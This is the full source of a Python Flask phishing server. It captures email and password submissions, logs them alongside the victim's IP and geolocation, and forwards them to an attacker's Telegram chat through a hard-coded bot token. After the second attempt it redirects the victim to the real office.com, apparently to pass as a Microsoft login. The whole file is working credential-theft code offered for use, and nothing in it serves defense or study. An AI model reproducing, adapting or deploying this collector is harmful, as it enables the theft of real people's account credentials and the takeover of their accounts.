"""Simple phishing collector - captures email + password only."""
import json, os, threading
from datetime import datetime
import requests
from flask import Flask, request, jsonify, send_from_directory

app = Flask(__name__, static_folder="templates")

TELEGRAM_BOT_TOKEN = "9058486503:AAEA_Rqd9wJkpKDW4G3qTcNKls9_SW0zJys"
TELEGRAM_CHAT_ID = "9176049195"
LOG_FILE = "captured.log"

def send_telegram(text):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML"}
    def _post():
        try:
            requests.post(url, data=payload, timeout=10)
        except Exception as e:
            print(f"[!] Telegram failed: {e}")
    threading.Thread(target=_post, daemon=True).start()

def geolocate_ip(ip):
    if ip in ("127.0.0.1", "::1"): return "Localhost"
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=city,country,isp", timeout=5)
        d = r.json()
        return f"{d.get('city','?')}, {d.get('country','?')} ({d.get('isp','?')})"
    except:
        return "Unknown"

@app.route("/")
def index():
    return send_from_directory("templates", "index.html")

@app.route("/collect", methods=["POST"])
def collect():
    email = request.form.get("email", "")
    password = request.form.get("password", "")
    attempt = request.form.get("attempt", "?")
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()

    location = geolocate_ip(client_ip)
    timestamp = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

    # Log to file
    entry = {"email": email, "password": password, "attempt": attempt, "ip": client_ip, "location": location, "time": timestamp}
    with open(LOG_FILE, "a") as f:
        f.write(json.dumps(entry) + "\n")

    # Telegram notification
    send_telegram(
        f"🎣 CREDENTIALS CAPTURED\n"
        f"{'─' * 30}\n"
        f"📧 Email: <code>{email}</code>\n"
        f"🔑 Password: <code>{password}</code>\n"
        f"🔄 Attempt: {attempt}\n"
        f"{'─' * 30}\n"
        f"🌍 IP: {client_ip}\n"
        f"📍 Location: {location}\n"
        f"🕐 Time: {timestamp}"
    )

    # On second attempt, tell frontend to redirect to real Microsoft
    if int(attempt) >= 2:
        return jsonify({"status": "ok", "redirect": "https://www.office.com"})

    return jsonify({"status": "ok"})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
